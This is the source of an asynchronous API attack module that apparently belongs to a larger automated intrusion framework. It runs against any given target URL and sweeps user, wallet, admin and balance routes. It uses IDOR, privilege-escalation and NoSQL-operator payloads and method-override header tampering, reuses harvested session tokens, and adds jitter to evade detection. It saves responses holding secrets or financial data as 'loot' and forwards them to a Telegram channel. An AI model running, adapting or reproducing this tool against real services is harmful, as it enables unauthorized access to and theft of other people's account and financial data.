#!/usr/bin/env python3
"""
API_FUZZER.PY v1.2 — Asynchronous API & IDOR Fuzzer
Features:
- Bounded concurrency semaphore & shared pooled AsyncClient (avoids per-endpoint connection storms)
- Per-endpoint & host circuit breakers for 5xx storms and ReadTimeout cascades
- Multi-method request support with IDOR/BOLA payload mutation & SHA-256 integrity fingerprinting
- HTTP method tampering & header override checks (X-HTTP-Method-Override, X-Original-URL)
- Consumes session tokens from the cognitive brain with header hygiene
- Loot persistence (loot_output/) & telemetry proof streaming with awaitable-safe dispatch
"""

import asyncio
import concurrent.futures
import hashlib
import inspect
import json
import random
import sys
import time
from typing import Any, Optional
import httpx

from modules.loot_logger import save_session_loot
from modules.telemetry import stream_proof
from modules.telegram_notifier import send_telegram_alert
from modules.behavioral_mimic import apply_behavioral_jitter, get_randomized_hints

FORBIDDEN_HEADER_NAMES = {"cookie", "set-cookie", "host", "content-length"}

SENSITIVE_RESPONSE_MARKERS = (
    "balance",
    "wallet",
    "email",
    "credit",
    "access_token",
    "admin",
    "role",
    "secret",
    "transactions",
    "users",
    "account_number",
)

SPA_SHELL_MARKERS = (
    'id="root"',
    'id="__next"',
    'id="__nuxt"',
    "login-form",
)

ERROR_PAGE_MARKERS = (
    "fatal error:",
    "uncaught runtimeexception",
    "stack trace:",
    "illuminate\\support\\facades",
    "traceback (most recent call last)",
    "internal server error",
)


def _sanitize_headers(headers: Optional[dict[str, Any]]) -> dict[str, str]:
    if not isinstance(headers, dict):
        return {}
    cleaned: dict[str, str] = {}
    for k, v in headers.items():
        if k is None or v is None:
            continue
        key = str(k).strip()
        if not key or key.lower() in FORBIDDEN_HEADER_NAMES:
            continue
        cleaned[key] = str(v)
    return cleaned


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


async def broadcast_tg_alert_async(loot_type: str, details: Any) -> None:
    try:
        await send_telegram_alert(loot_type, details)
    except Exception:
        pass


def broadcast_tg_alert_sync(loot_type: str, details: Any) -> None:
    """Schedules Telegram alerts non-blockingly when an event loop is running."""
    try:
        loop = asyncio.get_running_loop()
        if not loop.is_closed():
            task = loop.create_task(broadcast_tg_alert_async(loot_type, details))
            task.add_done_callback(lambda t: t.exception() if not t.cancelled() else None)
    except RuntimeError:
        try:
            asyncio.run(broadcast_tg_alert_async(loot_type, details))
        except Exception:
            pass


class APIFuzzer:
    def __init__(
        self,
        cognitive_operator=None,
        base_url: str = "",
        concurrency: int = 4,
        verify_ssl: bool = False,
        timeout: float = 10.0,
        max_5xx_per_endpoint: int = 3,
        max_host_5xx: int = 18,
        max_mutations_per_endpoint: int = 4,
    ):
        self.brain = cognitive_operator
        self.base_url = (base_url or "").rstrip("/")
        self.concurrency = max(1, min(int(concurrency), 12))
        self.verify_ssl = bool(verify_ssl)
        self.timeout = float(timeout)
        self.max_5xx_per_endpoint = max(1, int(max_5xx_per_endpoint))
        self.max_host_5xx = max(5, int(max_host_5xx))
        self.max_mutations_per_endpoint = max(1, int(max_mutations_per_endpoint))

        self.fuzzed_endpoints: set[str] = set()
        self.findings: list[dict[str, Any]] = []
        self.errors: list[dict[str, Any]] = []
        self.circuit_tripped_endpoints: set[str] = set()
        self.status_counts: dict[str, int] = {}
        self._seen_finding_hashes: set[str] = set()
        self._host_5xx_total = 0
        self._host_breaker_open = False
        self._semaphore = asyncio.Semaphore(self.concurrency)

        # IDOR / BOLA Escalation Mutation Vectors & Type-Juggling payloads
        self.mutation_parameters = [
            {"user_id": 1},
            {"user_id": 9999},
            {"account_id": 1},
            {"order_id": 1001},
            {"role": "admin"},
            {"is_admin": True},
            {"id": {"$gt": 0}},
            {"limit": -1},
        ]

    async def discover_endpoints(self, transport_client=None) -> list[str]:
        """Collects candidate API/documentation routes and merges brain-evaluated endpoints."""
        discovered = [
            "/api/v1/users",
            "/api/v1/user/profile",
            "/api/v1/wallet",
            "/api/users/1",
            "/api/account/balance",
            "/api/admin/settings",
            "/api/auth/me",
            "/api/v1/auth/session",
            "/api/dashboard",
            "/swagger/v1/swagger.json",
            "/openapi.json",
            "/docs",
            "/graphql",
            "/api/graphql",
            "/admin",
            "/dashboard",
            "/transactions",
        ]

        if self.brain and hasattr(self.brain, "evaluated_endpoints"):
            for ep in self.brain.evaluated_endpoints:
                clean_ep = str(ep).split(":")[0].strip()
                if clean_ep and clean_ep not in discovered:
                    discovered.append(clean_ep)

        return discovered

    def _build_base_headers(self) -> dict[str, str]:
        auth_headers: dict[str, str] = {}
        if self.brain and hasattr(self.brain, "session_tokens") and self.brain.session_tokens:
            for _, token_val in self.brain.session_tokens.items():
                if isinstance(token_val, str) and 0 < len(token_val) < 250:
                    token_str = token_val.strip()
                    auth_headers["Authorization"] = (
                        token_str if token_str.lower().startswith("bearer ") else f"Bearer {token_str}"
                    )

        headers: dict[str, str] = {
            "Accept": "application/json, text/plain, */*",
            **auth_headers,
        }
        headers.update(_sanitize_headers(get_randomized_hints()))
        return headers

    def _record_status(self, status_code: int) -> None:
        key = str(status_code)
        self.status_counts[key] = self.status_counts.get(key, 0) + 1

    def _record_error(self, endpoint: str, method: str, exc: Exception) -> None:
        detail = f"{type(exc).__name__}: {exc}".strip()
        self.errors.append({
            "endpoint": endpoint,
            "method": method,
            "error": detail,
        })
        self._record_status(0)
        sys.stdout.write(f"\033[91m[-] Fuzzer request error on {method} {endpoint}: {detail}\033[0m\n")

    async def _request_with_breaker(
        self,
        client: httpx.AsyncClient,
        method: str,
        url: str,
        endpoint: str,
        headers: dict[str, str],
        *,
        json_payload: Optional[dict[str, Any]] = None,
        endpoint_5xx_state: dict[str, int],
    ) -> Optional[httpx.Response]:
        if self._host_breaker_open or endpoint in self.circuit_tripped_endpoints:
            return None

        backoff = 0.25
        for attempt in range(2):
            try:
                if json_payload is not None:
                    resp = await client.request(method, url, headers=headers, json=json_payload)
                else:
                    resp = await client.request(method, url, headers=headers)

                code = int(resp.status_code)
                self._record_status(code)

                if code >= 500:
                    endpoint_5xx_state["count"] = endpoint_5xx_state.get("count", 0) + 1
                    self._host_5xx_total += 1
                    if endpoint_5xx_state["count"] >= self.max_5xx_per_endpoint:
                        self.circuit_tripped_endpoints.add(endpoint)
                        return resp
                    if self._host_5xx_total >= self.max_host_5xx:
                        self._host_breaker_open = True
                        return resp
                    await asyncio.sleep(backoff * (attempt + 1))
                    continue

                return resp
            except httpx.TimeoutException as exc:
                self._record_error(endpoint, method, exc)
                endpoint_5xx_state["timeouts"] = endpoint_5xx_state.get("timeouts", 0) + 1
                if endpoint_5xx_state["timeouts"] >= 2:
                    self.circuit_tripped_endpoints.add(endpoint)
                    return None
                await asyncio.sleep(backoff * (attempt + 1))
            except Exception as exc:
                self._record_error(endpoint, method, exc)
                return None
        return None

    async def fuzz_endpoint(self, endpoint: str, client: httpx.AsyncClient, transport_client=None) -> None:
        """Executes multi-method fuzzing, method tampering, and IDOR probing on a target API route."""
        async with self._semaphore:
            if endpoint in self.fuzzed_endpoints or self._host_breaker_open:
                return
            self.fuzzed_endpoints.add(endpoint)

            url = f"{self.base_url}{endpoint}" if not endpoint.startswith("http") else endpoint
            sys.stdout.write(f"\033[96m[API_FUZZER] Probing API target: {endpoint} (Breaker-Guarded)\033[0m\n")

            base_headers = self._build_base_headers()
            ep_state: dict[str, int] = {"count": 0, "timeouts": 0}

            # 1. Baseline GET & OPTIONS probe
            for method in ("GET", "OPTIONS"):
                if self._host_breaker_open or endpoint in self.circuit_tripped_endpoints:
                    return
                await asyncio.to_thread(apply_behavioral_jitter)
                await asyncio.sleep(random.uniform(0.10, 0.25))
                resp = await self._request_with_breaker(
                    client, method, url, endpoint, base_headers, endpoint_5xx_state=ep_state
                )
                if resp is not None and resp.status_code < 500:
                    await self._evaluate_response(
                        endpoint, method, resp.status_code, resp.text or "", None
                    )

            if endpoint in self.circuit_tripped_endpoints or self._host_breaker_open:
                return

            # 2. Bounded POST/PUT/PATCH IDOR mutations
            mutations = self.mutation_parameters[: self.max_mutations_per_endpoint]
            for payload in mutations:
                if self._host_breaker_open or endpoint in self.circuit_tripped_endpoints:
                    return
                await asyncio.sleep(random.uniform(0.10, 0.25))
                resp = await self._request_with_breaker(
                    client,
                    "POST",
                    url,
                    endpoint,
                    base_headers,
                    json_payload=payload,
                    endpoint_5xx_state=ep_state,
                )
                if resp is not None and resp.status_code < 500:
                    await self._evaluate_response(
                        endpoint, "POST", resp.status_code, resp.text or "", payload
                    )

            # 3. Single method-override check if endpoint did not trip breaker
            if endpoint not in self.circuit_tripped_endpoints and not self._host_breaker_open:
                override_headers = dict(base_headers)
                override_headers["X-HTTP-Method-Override"] = "GET"
                override_headers["X-Original-URL"] = endpoint
                ov_resp = await self._request_with_breaker(
                    client, "GET", url, endpoint, override_headers, endpoint_5xx_state=ep_state
                )
                if ov_resp is not None and ov_resp.status_code < 400:
                    await self._evaluate_response(
                        endpoint,
                        "METHOD_OVERRIDE_GET",
                        ov_resp.status_code,
                        ov_resp.text or "",
                        {"header_override": "GET"},
                    )

    async def _evaluate_response(
        self,
        endpoint: str,
        method: str,
        status: int,
        body: str,
        payload: Optional[dict[str, Any]],
    ) -> None:
        """Evaluates non-SPA, non-error 200/201 responses for sensitive field markers and persists evidence."""
        lower_body = (body or "").lower()
        stripped = body.strip()

        is_error_page = any(marker in lower_body for marker in ERROR_PAGE_MARKERS)
        is_spa = (
            any(marker in lower_body for marker in SPA_SHELL_MARKERS)
            or len(stripped) < 180
        )
        has_sensitive_data = any(k in lower_body for k in SENSITIVE_RESPONSE_MARKERS)

        if status in (200, 201) and not is_error_page and not is_spa and has_sensitive_data:
            loot_hash = hashlib.sha256(body.encode("utf-8", errors="ignore")).hexdigest()
            dedup_key = f"{endpoint}:{loot_hash}"
            if dedup_key in self._seen_finding_hashes:
                return
            self._seen_finding_hashes.add(dedup_key)

            sys.stdout.write(
                f"\033[91m[!!!] API FINDING [{method} {endpoint}] [HTTP {status}] [!!!]\033[0m\n"
            )

            loot_entry = {
                "endpoint": endpoint,
                "method": method,
                "status": status,
                "payload": payload,
                "integrity_hash": loot_hash,
                "evidence": body[:400],
                "module": "api_fuzzer",
            }
            self.findings.append(loot_entry)

            broadcast_tg_alert_sync(f"API Finding [{method}]", loot_entry)
            await _maybe_await(
                stream_proof(
                    "API_VULN_CONFIRMED",
                    f"{self.base_url}{endpoint}",
                    {"method": method},
                    body[:300],
                    loot_entry,
                )
            )
            await _maybe_await(
                save_session_loot(
                    target=self.base_url,
                    endpoint=endpoint,
                    finding_type=f"API_VULN_CONFIRMED_{method}",
                    status=status,
                    headers={},
                    body=body,
                    extra_loot=loot_entry,
                )
            )

            if self.brain and hasattr(self.brain, "attack_memory") and isinstance(self.brain.attack_memory, dict):
                self.brain.attack_memory.setdefault("confirmed_findings", []).append(loot_entry)

    async def run(self, transport_client=None) -> dict[str, Any]:
        """Main execution entrypoint called by engine.py or CognitiveOperator."""
        started = time.monotonic()
        sys.stdout.write(
            "[API_FUZZER] Starting asynchronous API reconnaissance & IDOR sweep...\n"
        )
        endpoints = await self.discover_endpoints(transport_client)

        async with httpx.AsyncClient(
            verify=self.verify_ssl,
            timeout=self.timeout,
            follow_redirects=True,
        ) as client:
            tasks = [self.fuzz_endpoint(ep, client, transport_client) for ep in endpoints]
            await asyncio.gather(*tasks, return_exceptions=False)

        elapsed = round(time.monotonic() - started, 3)
        sys.stdout.write(
            f"[+] API Fuzzer sweep complete across {len(endpoints)} routes "
            f"(5xx_total={self._host_5xx_total}, breakers={len(self.circuit_tripped_endpoints)}).\n"
        )
        return {
            "endpoints_swept": len(self.fuzzed_endpoints),
            "findings_count": len(self.findings),
            "errors_count": len(self.errors),
            "host_5xx_total": self._host_5xx_total,
            "host_breaker_open": self._host_breaker_open,
            "circuit_tripped_endpoints": sorted(self.circuit_tripped_endpoints),
            "status_counts": self.status_counts,
            "elapsed_sec": elapsed,
            "findings": self.findings,
            "errors": self.errors,
        }


# ============================================================
# COMPATIBILITY WRAPPER (Satisfies engine.py / main.py imports)
# ============================================================
async def run_api_fuzzer(
    target_url: str,
    concurrency: int = 4,
    verify_ssl: bool = False,
    timeout: float = 10.0,
) -> dict[str, Any]:
    """Standalone wrapper function for engine.py / worker invocation."""
    fuzzer = APIFuzzer(
        cognitive_operator=None,
        base_url=target_url,
        concurrency=concurrency,
        verify_ssl=verify_ssl,
        timeout=timeout,
    )
    return await fuzzer.run()


def _run_coro_sync(coro):
    try:
        loop = asyncio.get_running_loop()
    except RuntimeError:
        loop = None

    if loop and loop.is_running():
        with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
            return pool.submit(asyncio.run, coro).result()
    return asyncio.run(coro)


def run(input_data: dict[str, Any]) -> dict[str, Any]:
    """ORION worker entry point for api_fuzzer."""
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("base_url")
        or payload.get("target_url")
        or payload.get("url")
        or ""
    ).strip()

    if not target:
        return {
            "status": "skipped",
            "module": "api_fuzzer",
            "reason": "No 'target' or 'base_url' provided in input_data.",
        }

    concurrency = int(payload.get("concurrency") or 4)
    verify_ssl = bool(payload.get("verify_ssl", False))
    timeout = float(payload.get("timeout") or 10.0)

    summary = _run_coro_sync(
        run_api_fuzzer(
            target,
            concurrency=concurrency,
            verify_ssl=verify_ssl,
            timeout=timeout,
        )
    )
    return {
        "status": "completed",
        "module": "api_fuzzer",
        "target": target,
        **summary,
    }


if __name__ == "__main__":
    if len(sys.argv) > 1:
        res = run({"target": sys.argv[1]})
        print(json.dumps(res, indent=2))